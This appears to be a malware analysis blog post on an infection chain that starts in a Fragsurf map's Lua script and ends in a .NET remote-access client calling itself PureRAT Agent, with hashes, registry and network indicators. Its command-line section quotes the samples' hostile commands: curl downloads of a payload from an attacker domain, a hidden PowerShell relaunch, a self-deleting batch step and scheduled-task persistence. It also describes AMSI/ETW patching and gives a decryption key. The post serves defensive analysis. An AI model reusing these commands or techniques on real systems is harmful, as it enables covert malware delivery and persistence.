---
title: "PWS:Win32/Unknown!exe_fragsurf(map.json)"
description: "A six-stage chain that starts in a 187,100-byte Fragsurf map file (`map.json`) and ends in a 76,288-byte .NET Framework 4.0 x86 DLL whose assembly name is `inner`. The stages between them are a 966-byte batch file, the AutoHotkey 1.1.37.02 Unicode 32-bit interpreter (header timestamp 2024-03-16 06:02:19 UTC, can be altered) with a 706,599-byte script, a 346,463-byte x86 Donut shellcode and a 328,704-byte .NET loader named `Loader`. The DLL's embedded certificate names itself `PureRAT Agent` and the DLL reports version `4.4.1`. The .NET header timestamps (2080 and 2047) are reproducible-build values, not build dates."
authors: [Y2GX64]
category: Malware Analysis
date: 2026-10-24
---

*Analysis date: 9 December 2026. Static analysis with Ghidra (headless), ILSpy, monodis and Python; every encrypted stage was decrypted offline. Runtime evidence: one Triage run (sample 260915-smxkfsyfnh) with its packet capture, and one local Windows 10 run recorded with Procmon and Regshot. No binary, script or extracted component was executed for this write-up, and no host or URL found in the files was contacted.*

## Summary

A Fragsurf map file, `map.json`, contains an entity of class `brush_scriptable` with a Lua script. The script uses the `luanet` .NET bridge to download `https://goawaythisisntforyou.com/fs.bat` to the temporary folder and start it with `cmd.exe`. The batch file restarts itself in a hidden window, creates and hides `%LOCALAPPDATA%\Microsoft\Windows\Explorer\NotifyIcon\History\Cache\Settings`, downloads the AutoHotkey interpreter and a script to that folder with `curl`, starts the interpreter and deletes itself.

The AutoHotkey script copies the interpreter and itself to `%APPDATA%\Microsoft\Windows\Security\Health\` as `SecurityHealthSystray.exe` and `HealthTelemetry.ahk`, registers the logon task `HealthTelemetrySync`, and runs an encrypted x86 Donut shellcode in its own process. **The script's code is not analysed in this post and is left for manual analysis**; the post records its hashes and the runtime events observed while it ran.

The Donut shellcode loads the .NET runtime, starts a .NET loader in a new AppDomain, and that loader decrypts and runs the final DLL. The DLL is a remote-access client: it collects a host report (hardware-based ID, user, OS, antivirus products, camera presence, a screenshot, the foreground window, and a list of installed wallet extensions and wallet applications, by name only), connects over TLS 1.0 to `104.254.90.162:28471` with a pinned self-signed certificate, and runs .NET plugins sent by the server, keeping them in the registry under `HKCU\Software\<host ID>`.

**Both runtime runs started at the AutoHotkey stage, and the server never returned application data.** In the Triage run, 13 connection attempts to `104.254.90.162:28471` received no SYN-ACK. In the local run, 29 TCP connections were established, and each was closed by the remote side about 19.5 s after a 95-byte send. No plugin, command or data upload was observed. The map and batch stages were not run in either environment.

| | |
|---|---|
| Sample set | `map.json`, `fs.bat`, `AutoHotkeyU64.exe`, `AutoHotkeyU64.ahk`; extracted `donut_shellcode.bin`, `payload_module.exe`, `payload_inner.dll` |
| Final payload SHA-256 | `a459baddff76c32d77d5f566468b368d70663b253d9b4ad1a7cb14f3ae924bbb` (`inner`, .NET DLL) |
| Detection-style name | `PWS:Win32/Unknown!exe(fragsurf)`, converted from the case label `PWSWin32Unknown!exe_fragsurf`; not verified against a vendor detection feed. Platform mismatch: the final payload and the loader are .NET (MSIL), the shellcode is x86, and the first two stages are a JSON/Lua map and a batch file. The analysed code reports wallet presence by name and does not read wallet contents; content theft would depend on server-supplied plugins, none of which is in the evidence. |
| Self-name | Certificate subject `CN=PureRAT Agent`; version string `4.4.1` |
| Environment | Triage Windows 10 (win10v2004-20260911-en, user `Admin`) and Windows 11 (win11-20260911-en); local Windows 10 host `DESKTOP-EMBRA04`, user `w10analysis` |
| Evidence | Case files; Triage report and `260915-smxkfsyfnh-behavioral1.pcapng` (844 packets); `autorunlog.CSV` (Procmon, 1,369 events); `~res-x64.txt` (Regshot, 419 changes) |

A standalone execution-chain report accompanies this post.

## Concepts used in this sample

- **Map entity script.** The Fragsurf map format stores entities as JSON objects. A `brush_scriptable` entity carries a `Script` value in Lua. In this map the script calls .NET types through `luanet`, which gives it file, network and process access.
- **AutoHotkey as a script host.** The AutoHotkey interpreter is a general-purpose scripting program. Run without arguments, it loads the script of the same base name from its own folder. The behaviour of this stage is defined by the script, not by the interpreter.
- **Donut.** An open-source generator of position-independent shellcode that loads .NET assemblies, PE files or scripts from memory. Its configuration (the "instance") is encrypted with the Chaskey cipher in counter mode, and its API names are stored as Maru hashes.
- **CLR hosting.** Unmanaged code can start the .NET runtime through `ICLRMetaHost` and `ICorRuntimeHost`, create an AppDomain and load an assembly from a byte array, without a file on disk.
- **AMSI and ETW.** The Antimalware Scan Interface lets security products scan script and assembly content. Event Tracing for Windows records runtime events. The Donut stub changes both in its own process.
- **Certificate pinning.** The client accepts the TLS server only if its certificate equals the one in the configuration, instead of validating it against trusted roots.
- **protobuf-net.** A .NET library for Protocol Buffers serialisation, used here to encode all messages between the client and the server.

## High-level overview

<figure class="art-fig art-diagram"><div class="fig-head"><div class="fig-title">Execution chain</div><div class="fig-sub">Six stages from the map file to the .NET client; dashed boxes were not observed at runtime</div></div><div class="fig-draw"><svg viewBox="0 0 760 330" role="img" aria-label="Chain: map.json Lua script downloads fs.bat; fs.bat downloads AutoHotkeyU64.exe and AutoHotkeyU64.ahk; the script registers the HealthTelemetrySync task and runs Donut shellcode; Donut loads the .NET Loader; the Loader runs inner, which connects to 104.254.90.162 port 28471" xmlns="http://www.w3.org/2000/svg" font-family="inherit" font-size="12">
<defs><marker id="fsa" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto"><path d="M0,0 L10,5 L0,10 z" fill="var(--ink-3)"/></marker></defs>
<g fill="var(--bg)" stroke="var(--ink-3)" stroke-width="1.2">
<rect x="10" y="20" width="170" height="62" rx="3" stroke-dasharray="3 2"/>
<rect x="210" y="20" width="170" height="62" rx="3" stroke-dasharray="3 2"/>
<rect x="410" y="20" width="170" height="62" rx="3"/>
<rect x="410" y="132" width="170" height="62" rx="3"/>
<rect x="210" y="132" width="170" height="62" rx="3"/>
<rect x="10" y="132" width="170" height="62" rx="3"/>
<rect x="10" y="244" width="170" height="62" rx="3" stroke="var(--accent)"/>
<rect x="600" y="20" width="150" height="62" rx="3"/>
</g>
<g fill="var(--ink)">
<text x="20" y="42" font-weight="600">1. map.json</text><text x="20" y="60">brush_scriptable, Lua</text><text x="20" y="75">WebClient → %TEMP%\fs.bat</text>
<text x="220" y="42" font-weight="600">2. fs.bat</text><text x="220" y="60">hidden relaunch, curl ×2</text><text x="220" y="75">NotifyIcon\…\Settings</text>
<text x="420" y="42" font-weight="600">3. AutoHotkey + .ahk</text><text x="420" y="60">script not analysed</text><text x="420" y="75">(manual analysis)</text>
<text x="610" y="42" font-weight="600">Task</text><text x="610" y="60">HealthTelemetrySync</text><text x="610" y="75">logon, Security\Health</text>
<text x="420" y="154" font-weight="600">4. Donut x86</text><text x="420" y="172">Chaskey instance</text><text x="420" y="187">AMSI/ETW, CLR v4</text>
<text x="220" y="154" font-weight="600">5. Loader (.NET)</text><text x="220" y="172">PCLoader: 3DES-CBC</text><text x="220" y="187">+ GZip → Assembly.Load</text>
<text x="20" y="154" font-weight="600">6. inner (.NET)</text><text x="20" y="172">host report, plugins</text><text x="20" y="187">HKCU\Software\&lt;host ID&gt;</text>
<text x="20" y="266" font-weight="600" fill="var(--accent)">104.254.90.162:28471</text><text x="20" y="284">TLS 1.0, pinned cert</text><text x="20" y="299">CN=PureRAT Agent</text>
</g>
<g stroke="var(--ink-3)" stroke-width="1.2" fill="none" marker-end="url(#fsa)">
<path d="M180,51 L208,51"/><path d="M380,51 L408,51"/><path d="M580,51 L598,51"/>
<path d="M495,82 L495,130"/><path d="M410,163 L382,163"/><path d="M210,163 L182,163"/><path d="M95,194 L95,242"/>
</g>
<g fill="var(--ink-3)" font-size="11"><text x="200" y="230">Observed: stages 3–6 and the task (Procmon, Regshot, Triage).</text><text x="200" y="246">Read from the code only: stages 1–2 (dashed).</text></g>
</svg></div><figcaption>Solid boxes are stages with runtime evidence. The dashed boxes, the map script and the batch file, were read from the files only: both runtime runs started the AutoHotkey interpreter directly.</figcaption></figure>

The map and batch stages fetch the next stage from the same host, `goawaythisisntforyou.com`. From the AutoHotkey stage onwards, everything runs inside one process: the interpreter (`AutoHotkeyU64.exe`, later `SecurityHealthSystray.exe`). The Donut shellcode, the .NET loader and the final DLL are never written to disk. The only stage-6 file artefacts are the temporary certificate files and the registry key named after the host ID.

## Indicators of compromise

### Files

| Path | Status | Hash | Role |
|---|---|---|---|
| `%TEMP%\fragsurf_payload.log` | Dropped | not available | Status log of the map script (code only) |
| `C:\Users\w10analysis\AppData\Roaming\Microsoft\Windows\Security\Health\SecurityHealthSystray.exe` | Dropped | `ba35b8b4346b79b8bb4f97360025cb6befaf501b03149a3b5fef8f07bdf265c7` | Copy of the interpreter, task program (local run; Triage: `C:\Users\Admin\…`) |
| `C:\Users\w10analysis\AppData\Roaming\Microsoft\Windows\Security\Health\HealthTelemetry.ahk` | Dropped | 706,477 bytes; not hashed in the local run | Copy of the script, task argument |
| `C:\Users\W10ANA~1\AppData\Local\Temp\HealthTelemetrySync.xml` | Dropped | `8766d7e74f0b798a5d5724fc564cebc24537aced5d727569023d38f6882b4555` (Triage copy) | Task definition, deleted after use |
| `C:\Users\w10analysis\AppData\Local\Temp\TmpC8E6.tmp`, `TmpC916.tmp` | Dropped | 2,366 bytes each; deleted | Certificate import files from stage 6 (local run) |
| `C:\Users\Admin\AppData\Local\Temp\Tmp31CA.tmp` | Dropped | `1d3317a17a6a84a465c3751fa53e173be326e5e095079fa5ef96d28cc41cb273` | Same certificate (Triage run) |
| `%TEMP%\fs.bat` | Downloaded | `c8fc165d2fbc8c75c456ccbd053e37d59d52c4fe4dc5e7d3d360f80e9d511966` | Batch stage written by the map script (code only) |
| `%LOCALAPPDATA%\Microsoft\Windows\Explorer\NotifyIcon\History\Cache\Settings\AutoHotkeyU64.exe` | Downloaded | `ba35b8b4346b79b8bb4f97360025cb6befaf501b03149a3b5fef8f07bdf265c7` | AutoHotkey 1.1.37.02 interpreter (code only) |
| `%LOCALAPPDATA%\Microsoft\Windows\Explorer\NotifyIcon\History\Cache\Settings\AutoHotkeyU64.ahk` | Downloaded | `a1d68abac0c47bcb91ec1caa2dbdabde2203ab04d037639f38a199beb52a07d4` | Script (case-folder copy; code only) |
| `C:\Users\Admin\Documents\to_triage\to_triage\AutoHotkeyU64.ahk` | Pre-existing | `6d7964cbea524f1eed127ad1d5e5f1773cee2d775b400807863b37cdd3097a5c` | Modified copy of the script in `to_triage.zip` (`ee66d0c3692ddfd02457bc1a83aca52fef219f798d6f9c7cbd96cd76448abb4b`) |
| `C:\Users\w10analysis\Documents\AutoHotkeyU64.exe` | Pre-existing | `ba35b8b4346b79b8bb4f97360025cb6befaf501b03149a3b5fef8f07bdf265c7` | Start point of the local run (placed by the analyst) |
| `map.json` (Fragsurf map folder) | Pre-existing | `2c4a635facdb1f4109fddbbc27a9aeddd2b7eb44080955274524b6933bcc62a9` | Map with the `brush_scriptable` script |

<figure class="art-fig"><div class="fig-head"><div class="fig-title">Files written to Security\Health</div><div class="fig-sub">ProcDOT view of the local run</div></div><div class="fig-draw"><img src="/shared/img/PWSWin32Unknown!exe_fragsurf/procdot-dropped-files.jpg" alt="ProcDOT nodes for C:\Users\w10analysis\AppData\Roaming\Microsoft\Windows\Security\Health\SecurityHealthSystray.exe and HealthTelemetry.ahk, each with an incoming write edge" width="917" height="181" loading="lazy" /></div></figure>

### Registry

Observed (Regshot, local run):

| Key | Values |
|---|---|
| `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tree\HealthTelemetrySync` | `SD`, `Id` = `{0983C479-47D6-43ED-9080-AB7654443718}`, `Index` = 0x2 |
| `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tasks\{0983C479-47D6-43ED-9080-AB7654443718}` | `Path` = `\HealthTelemetrySync`, `Description` = `Windows Security health monitoring`, `URI`, `Hash`, `Schema` = 0x00010002, `Triggers`, `Actions`, `DynamicInfo` |
| `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Logon\{0983C479-47D6-43ED-9080-AB7654443718}` | — |
| `HKU\S-1-5-21-3777368691-943496736-2945925315-1001\SOFTWARE\BFBF17313E78D6A516263FFF0278ECB8` | none (key only) |

The `Actions` value decodes to `C:\Users\w10analysis\AppData\Roaming\Microsoft\Windows\Security\Health\SecurityHealthSystray.exe` with arguments `"C:\Users\w10analysis\AppData\Roaming\Microsoft\Windows\Security\Health\HealthTelemetry.ahk"` and working directory `C:\Users\w10analysis\AppData\Roaming\Microsoft\Windows\Security\Health`; `Triggers` names `DESKTOP-EMBRA04\w10analysis`. The `HKU\…\SOFTWARE\<32 hex>` key equals the stage-6 host ID for this computer and user.

From the code only: binary values under `HKCU\Software\<host ID>` holding a server-sent configuration (value name = host ID) and plugins (value name chosen by the server); `HKCU\Software\Bitcoin\Bitcoin-Qt`, `…\Dash\Dash-Qt`, `…\Litecoin\Litecoin-Qt` value `strDataDir` read for the wallet presence list.

The Procmon export contains no registry operations, so registry reads and writes by the process are not recorded in the evidence used for this post; the registry changes above come from Regshot.

### Mutexes

Stage 6 calls `new Mutex(false, <name>)` with the configured name, but the configuration has no name, so the mutex is unnamed and no named mutex exists. The Triage report lists no mutex. Mutex creation by the other stages is not recorded in the evidence used for this post (the Procmon export has no handle events).

### Command lines

Observed:

```text
"C:\Users\w10analysis\Documents\AutoHotkeyU64.exe"
C:\Windows\system32\cmd.exe /c schtasks /Create /F /TN "HealthTelemetrySync" /XML "C:\Users\W10ANA~1\AppData\Local\Temp\HealthTelemetrySync.xml"
C:\Windows\system32\cmd.exe /c schtasks /Query /TN "HealthTelemetrySync"
"C:\Users\Admin\Documents\to_triage\to_triage\AutoHotkeyU64.exe"
C:\Windows\system32\cmd.exe /c schtasks /Create /F /TN "HealthTelemetrySync" /XML "C:\Users\Admin\AppData\Local\Temp\HealthTelemetrySync.xml"
schtasks /Create /F /TN "HealthTelemetrySync" /XML "C:\Users\Admin\AppData\Local\Temp\HealthTelemetrySync.xml"
C:\Windows\system32\cmd.exe /c schtasks /Query /TN "HealthTelemetrySync"
schtasks /Query /TN "HealthTelemetrySync"
C:\Users\Admin\AppData\Roaming\Microsoft\Windows\Security\Health\SecurityHealthSystray.exe
```

Task action (observed in the task definition, not seen executing):

```text
C:\Users\w10analysis\AppData\Roaming\Microsoft\Windows\Security\Health\SecurityHealthSystray.exe "C:\Users\w10analysis\AppData\Roaming\Microsoft\Windows\Security\Health\HealthTelemetry.ahk"
```

From the code only (map and batch stages, and the disabled stage-6 install option):

```text
cmd.exe /c "%TEMP%\fs.bat"
powershell -NoProfile -WindowStyle Hidden -Command "Start-Process cmd -ArgumentList '/c \"\"%~f0\" go\"' -WindowStyle Hidden"
attrib +h "%LOCALAPPDATA%\Microsoft\Windows\Explorer\NotifyIcon\History\Cache\Settings"
curl -sL -o "%LOCALAPPDATA%\Microsoft\Windows\Explorer\NotifyIcon\History\Cache\Settings\AutoHotkeyU64.exe" "https://goawaythisisntforyou.com/AutoHotkeyU64.exe"
curl -sL -o "%LOCALAPPDATA%\Microsoft\Windows\Explorer\NotifyIcon\History\Cache\Settings\AutoHotkeyU64.ahk" "https://goawaythisisntforyou.com/AutoHotkeyU64.ahk"
cmd /c "timeout /t 3 /nobreak >nul & del /f /q ""%~f0"""
powershell.exe -NoProfile -ExecutionPolicy Bypass -Enc <Base64 of Register-ScheduledTask …>   (stage 6, disabled in this configuration)
```

### Network

| Indicator | Port / protocol | Source | Evidence |
|---|---|---|---|
| `https://goawaythisisntforyou.com/fs.bat` | 443, HTTPS | Map script | Code only |
| `https://goawaythisisntforyou.com/AutoHotkeyU64.exe`, `/AutoHotkeyU64.ahk` | 443, HTTPS | `fs.bat` | Code only |
| `104.254.90.162` | 28471/TCP, TLS 1.0 | Stage 6 | Observed (Triage SYN only; local run TCP connections) and in the decoded configuration |
| Server certificate `CN=PureRAT Agent`, SHA-1 `DD2604EC86B1900B25587E466E3E58F290352DD7`, serial `ECCFA75B03976BC7` | — | Stage 6 | Configuration; not seen on the wire |

No DNS query for `goawaythisisntforyou.com` appears in the Triage capture, consistent with the runs starting at stage 3. The client uses the IP literal, so no DNS query precedes its connections.

### Packet correlation

Triage capture `260915-smxkfsyfnh-behavioral1.pcapng` (guest `10.127.0.150`, 844 frames, 490.8 s):

| Frames | Time (s) | Flow | Content |
|---|---|---|---|
| 640–843 | 161.58–489.46 | `10.127.0.150` → `104.254.90.162:28471` | 13 TCP sessions (source ports 49901, 49902, 49903, 49904, 49905, 49908, 49909, 49911, 49913, 49916, 49917, 49918, 49919), 5 SYNs each, about 26 s apart; 65 frames, 4,290 bytes out, no reply |
| 513–521 | 92.6 | `c.pki.goog` | CRL downloads `/r/r1.crl`, `/wr2/oBFYYahzgVI.crl`, user agent `Microsoft-CryptoAPI/10.0`; before the first C2 SYN; not linked to the sample |
| others | — | `login.live.com`, `ctldl.windowsupdate.com`, `slscr.update.microsoft.com`, `fe3cr.delivery.mp.microsoft.com`, `dl.delivery.mp.microsoft.com`, `nexusrules.officeapps.live.com`, `dns.msftncsi.com`, `self.events.data.microsoft.com`, `oneocsp.microsoft.com`, NBNS | Windows background traffic |

The 26 s interval matches the client's reconnect loop: a 5 s sleep plus the operating system's SYN retransmission time-out on each failed `Socket.Connect`.

Local run (Procmon only, no capture): 29 `TCP Connect` from `192.168.122.205` (ports 49695–49739) to `104.254.90.162:28471`, 22:20:01.28 to 22:31:29.47 local time (UTC−7). Each session: one 95-byte send, a zero-length receive about 19.5 s later (connection closed by the remote side), disconnect 5 s later, then a new connection; about 24.5 s per cycle. The 95-byte send is consistent with a TLS 1.0 ClientHello. Whether the remote endpoint was the configured server or a network simulation in the lab is not established.

### Cross-run consistency

| Item | Triage | Local |
|---|---|---|
| Script used | `to_triage.zip` copy, 706,477 bytes | `HealthTelemetry.ahk` written at 706,477 bytes, so the same modified copy, not the 706,599-byte case-folder file |
| Task | `schtasks /Create … /XML …HealthTelemetrySync.xml`, `/Query` | Same command lines; task in Regshot |
| Copies in `Security\Health` | `SecurityHealthSystray.exe` (`ba35b8…`) | `SecurityHealthSystray.exe` (914,432 bytes), `HealthTelemetry.ahk` |
| Certificate temp file | `Tmp31CA.tmp` (`1d3317…`) | `TmpC8E6.tmp`, `TmpC916.tmp` (2,366 bytes) |
| C2 | 13 attempts, no SYN-ACK | 29 connections, closed by remote |
| Windows 11 run | Only `explorer.exe`; no signatures, files or network | — |

Both scripts carry the same encrypted data and decrypt to the same shellcode (`343ed0db…1e56`).

### Other indicators

In-memory components (never written to disk by the chain; extracted statically for this analysis):

| Component | SHA-256 | Size |
|---|---|---|
| Donut shellcode | `343ed0db6298b63dc40da1395da960d39954c055cd0e3ff18bf5f98a3e651e56` | 346,463 bytes |
| .NET loader `Loader` | `b947784a802dffb0b691bd1736896ba25f7aae37c1f2073b69d9ce5e664e25d9` | 328,704 bytes |
| .NET client `inner` | `a459baddff76c32d77d5f566468b368d70663b253d9b4ad1a7cb14f3ae924bbb` | 76,288 bytes |
| protobuf-net 2.4.0.0 (loader resource) | `b2a66e9864f81c2800a5afef4bfd1faf7c910e5a43ea2eb9dbb15c8ab6ffc633` | 288,256 bytes |

- Scheduled task `\HealthTelemetrySync`, description `Windows Security health monitoring`, logon trigger for the current user.
- Host ID `BFBF17313E78D6A516263FFF0278ECB8` (local run): uppercase MD5 of WMI processor ID, disk serial, memory serial, user domain and `user[domain]`; varies per computer.
- Donut AppDomain name `MWMPCR6C`; Donut instance signature `CFP6X6P9` (in memory).
- Loader 3DES key `U/LUysaDsLkoFH4Q74xiv4afOwccmk0c`, IV `mfBIjjvq5t4=`.
- Client version string `4.4.1`; group `Default`.
- Build paths in `map.json` `PackageRoots`: `C:\git\fragsurf-good\Editor\src\textures\`, `C:\git\fragsurf-good\Chisel\Source\Chisel.Editor\bin\x64\Release\Content\Textures\Tools`.

## Execution flow

### 1. Map script downloads the batch file

Read from the code (`map.json`, `Root.Children[34]`, `brush_scriptable`, `UniqueId` 99999, `TargetName` `payload`). The Lua script loads `System` and `System.Core`, imports `Path`, `File`, `WebClient`, `Process` and `ProcessStartInfo`, downloads `https://goawaythisisntforyou.com/fs.bat` to `Path.Combine(Path.GetTempPath(), 'fs.bat')`, and starts `cmd.exe /c "<path>"` with `UseShellExecute = false`. It writes `ok: <path>` or `err: <message>` to `%TEMP%\fragsurf_payload.log`. When the game runs the entity's script was not analysed. Network activity: not established (not run in either environment).

<figure class="art-fig"><div class="fig-head"><div class="fig-title">The scriptable entity in map.json</div><div class="fig-sub">The brush_scriptable entity and the start of its Script value</div></div><div class="fig-draw"><img src="/shared/img/PWSWin32Unknown!exe_fragsurf/map-json-script.jpg" alt="Text editor showing map.json with an Entity object of ClassName brush_scriptable whose KeyValuePairs contain a Script value starting with luanet.load_assembly('System') and luanet.load_assembly('System.Core')" width="1531" height="150" loading="lazy" /></div></figure>

### 2. Batch file stages the interpreter and script

Read from the code (`fs.bat`). Without the argument `go`, the file restarts itself through `powershell -WindowStyle Hidden … Start-Process cmd … -WindowStyle Hidden` and exits. In the hidden instance it creates `%LOCALAPPDATA%\Microsoft\Windows\Explorer\NotifyIcon\History\Cache\Settings`, marks it hidden with `attrib +h`, downloads `AutoHotkeyU64.exe` and `AutoHotkeyU64.ahk` with `curl -sL`, and starts the interpreter only if the files exceed 800,000 and 500,000 bytes. It then deletes itself after a 3 s `timeout`. Network activity: not established.

### 3. AutoHotkey script: copies, task and shellcode

Observed (Procmon PID 6368; Triage PID 3324). The script's code is not analysed in this post. While it ran, the process created `…\AppData\Roaming\Microsoft\Windows\Security\Health\`, wrote `SecurityHealthSystray.exe` (914,432 bytes) and `HealthTelemetry.ahk` (706,477 bytes), checked for `HealthTelemetry.dat` (not found), wrote and deleted `%TEMP%\HealthTelemetrySync.xml`, ran `cmd.exe /c schtasks /Create /F /TN "HealthTelemetrySync" /XML …` and `cmd.exe /c schtasks /Query /TN "HealthTelemetrySync"`, and loaded `bcrypt.dll` and `amsi.dll` (22:19:52.32). The shellcode it runs was recovered offline from the script's data. Network activity: none attributed to this stage.

<figure class="art-fig"><div class="fig-head"><div class="fig-title">HealthTelemetrySync task action</div><div class="fig-sub">Task Scheduler on the local host after the run</div></div><div class="fig-draw"><img src="/shared/img/PWSWin32Unknown!exe_fragsurf/task-action.jpg" alt="Task Scheduler properties of HealthTelemetrySync, Actions tab, with the Edit Action dialog showing program SecurityHealthSystray.exe under Microsoft\Windows\Security\Health, argument HealthTelemetry.ahk and a start-in folder under C:\Users\w10analysis" width="943" height="633" loading="lazy" /></div></figure>

### 4. Donut shellcode starts the .NET runtime

Read from the code (0x51BC5, 0x52EA0, 0x52030, 0x5212B, 0x52C91, 0x53270) and consistent with the runtime image loads. The stub decrypts its instance with Chaskey-CTR and checks the MAC, resolves 63 APIs by hash, patches `AmsiScanBuffer`/`AmsiScanString` and `EtwEventWrite` in the process, starts CLR `v4.0.30319` through `ICLRMetaHost`/`ICorRuntimeHost`, creates AppDomain `MWMPCR6C`, loads the embedded .NET EXE from a byte array and invokes its entry point. Procmon shows `mscoree.dll`, the CLR v4 runtime and native images loading into the AutoHotkey process right after `amsi.dll`. The patches themselves are not visible in the evidence. Network activity: none.

### 5. .NET loader decrypts the client

Read from the code (`PCLoader::Main`, token 0x06000005, RVA 0x20F8; `PCLoader::R`, 0x06000003, 0x2068). The loader decrypts the resource `PayloadSource.zip` with 3DES-CBC, skips a 4-byte length, decompresses the GZip data, loads the resulting assembly and invokes its first public static parameterless `void` method. It serves `protobuf-net` from a second resource when the CLR asks for it. Observed indirectly: Procmon shows the CLR probing for `protobuf-net, Version=2.4.0.0, PublicKeyToken=257b51d87d2e4d67` and for `inner.dll`/`inner.exe` in the GAC and in `C:\Users\w10analysis\Documents\`. Network activity: none.

### 6. Client: host report and connection

Observed (temp certificate files, WMI and network DLL loads, TCP connections, registry key) and read from the code (`GClass0::smethod_0` 0x0600008B/0x77D3, `Class9::smethod_4` 0x06000080/0x6CD0). The client decodes its configuration and imports the certificate (`TmpC8E6.tmp` and `TmpC916.tmp` at 22:19:52.98–22:19:53.04). It creates an unnamed mutex, computes the host ID with WMI (`wbemprox.dll` loaded at 22:19:58), opens `HKCU\Software\BFBF17313E78D6A516263FFF0278ECB8`, and connects to `104.254.90.162:28471` (first connect 22:20:01.28, after `secur32`, `mswsock` and `schannel` loaded). The install option and the sleep-prevention option are off. Network activity: TCP connections in both runs; no TLS session or application data observed.

### 7. Commands and plugins

Read from the code only (`Class2::method_0` 0x06000051/0x4EBC, `Class5::method_1` 0x06000069/0x66E0, `Class1::smethod_0` 0x0600000E/0x2094). After the TLS handshake, the client sends the host report and answers pings with a new screenshot, the idle time and the foreground window title. It stores server-sent configurations and plugins under `HKCU\Software\<host ID>`, and loads plugins with `Assembly.Load` and invokes them. Not observed: no server reply was recorded in either run. Network activity: not established beyond the TCP connections.

### Sandbox tags and heuristics reviewed

Triage behavioral1 (score 10, family `DonutLoader`):

- **donutloader, loader.** Supported. The decrypted shellcode is a Donut x86 loader with a valid instance MAC. Attributed to `AutoHotkeyU64.exe` (memory dumps of PID 3324).
- **persistence; T1053/T1053.005 Scheduled Task.** Supported. `schtasks /Create … HealthTelemetrySync` from PID 3324, and the task in the local Regshot.
- **execution; T1059/T1059.003.** Supported. `cmd.exe /c schtasks …` from PID 3324.
- **Executes dropped EXE.** Supported for `SecurityHealthSystray.exe` (a copy of the interpreter). It started without arguments in Triage; what started it is not established.
- **WriteProcessMemory.** Not supported as injection. The pairs listed (3324→cmd 804, 804→schtasks 2968, 3324→cmd 5948, 5948→schtasks 1624, OpenWith 5312→notepad 1244) are parent-to-child process creation. No code in the analysed stages writes to another process.
- **ransomware; "Notepad ransom note".** False positive. Attributed to `NOTEPAD.EXE` opening `C:\Users\Admin\Documents\to_triage\to_triage\AutoHotkeyU64.ahk` through `OpenWith.exe`, a sandbox action on the script file. No encryption of user files exists in the analysed code.
- **SetWindowsHookEx, Modifies registry class.** Attributed to `OpenWith.exe`, a lab artefact.
- **FindShellTrayWindow.** Attributed to `NOTEPAD.EXE`, a lab artefact.
- **discovery; T1614/T1614.001 System Language Discovery.** Not supported for the sample. The NLS `Language` key reads are attributed to several processes, including system processes, and no analysed stage queries the language.
- **Unsigned PE.** Correct: the interpreter has no Authenticode signature.

Triage behavioral2 (Windows 11): no signatures, no network and no files; only `explorer.exe` ran.

## Reverse engineering notes

Addresses are file offsets for the shellcode, and metadata tokens with method RVAs for the .NET stages. The full per-function notes, decrypted components and scripts are in the case's RE folder.

### Stage 1: map.json

| Item | Detail |
|---|---|
| File | 187,100 bytes, `2c4a635facdb1f4109fddbbc27a9aeddd2b7eb44080955274524b6933bcc62a9` |
| Entities | `info_player_spawn`, `env_sun`, `model`, `brush_scriptable` (`Root.Children[34]`, `UniqueId` 99999, `TargetName` `payload`, `Enabled` `True`, position `431.8228 256 -639.5801`) and 31 brushes |
| Script | Lua through `luanet`; `WebClient.DownloadFile`, `ProcessStartInfo{FileName='cmd.exe', Arguments='/c "<dst>"', UseShellExecute=false}`, `Process.Start`, `File.WriteAllText` to `fragsurf_payload.log`; wrapped in `pcall` |
| Companion | `worldgeometry.json` (`Meshes` only, no script) |

### Stage 2: fs.bat

966 bytes, `c8fc165d2fbc8c75c456ccbd053e37d59d52c4fe4dc5e7d3d360f80e9d511966`. `BASE=https://goawaythisisntforyou.com`; hidden relaunch with the marker argument `go`; `mkdir`, `cd /d`, `attrib +h`; two `curl -sL -o` downloads; size gates `GTR 800000` (exe) and `GTR 500000` (script); `start "" "%DIR%\AutoHotkeyU64.exe"`; `start /b "" cmd /c "timeout /t 3 /nobreak >nul & del /f /q ""%~f0"""`.

### Stage 3: AutoHotkey interpreter and script

| File | Detail |
|---|---|
| `AutoHotkeyU64.exe` = `SecurityHealthSystray.exe` | 914,432 bytes, `ba35b8b4346b79b8bb4f97360025cb6befaf501b03149a3b5fef8f07bdf265c7`; PE32 x86 GUI; version resource AutoHotkey Unicode 32-bit 1.1.37.02 (the `U64` in the name does not match); unsigned; imphash `471485476459c716374c5ae96580f71f`; header timestamp 2024-03-16 06:02:19 UTC. Identified by its version resource; not reverse engineered. |
| `AutoHotkeyU64.ahk` = `HealthTelemetry.ahk` | 706,599 bytes, 805 lines, `a1d68abac0c47bcb91ec1caa2dbdabde2203ab04d037639f38a199beb52a07d4`. **Not analysed; left for manual analysis.** |
| `to_triage.zip` script | 706,477 bytes, `6d7964cbea524f1eed127ad1d5e5f1773cee2d775b400807863b37cdd3097a5c`; modified copy of the above, same encrypted data |

### Stage 4: Donut x86 shellcode

`donut_shellcode.bin`, 346,463 bytes, `343ed0db6298b63dc40da1395da960d39954c055cd0e3ff18bf5f98a3e651e56`. Ghidra headless, raw x86-32, base 0.

| Address | Ghidra name | Role | Callers → callees |
|---|---|---|---|
| 0x00000 | — | `call 0x51BC5`; the instance (0x51BC0 bytes) follows | thread start → 0x51BC5 |
| 0x51BC5 | FUN_00051bc5 | Takes the instance pointer; original entry point 0, so no extra thread | 0x00000 → 0x52EA0 |
| 0x52EA0 | FUN_00052ea0 | Main: allocate and copy instance; Chaskey-CTR decrypt from +0x23C; MAC check; load `ole32;oleaut32;wininet;mscoree;shell32`; resolve 63 APIs; AMSI and ETW routines (bypass option 3, continue on failure); no compression; .NET path; exit option 1 (thread exit) | 0x51BC5 → 0x54447, 0x545B4, 0x5448A, 0x5424E, 0x52030, 0x5212B, 0x52C91, 0x53270, 0x5275D |
| 0x52030 | FUN_00052030 | Overwrites the starts of `AmsiScanBuffer` and `AmsiScanString` so that they report a clean result; skipped if `amsi.dll` is not loaded | 0x52EA0 → 0x5424E, 0x542EC, VirtualProtect |
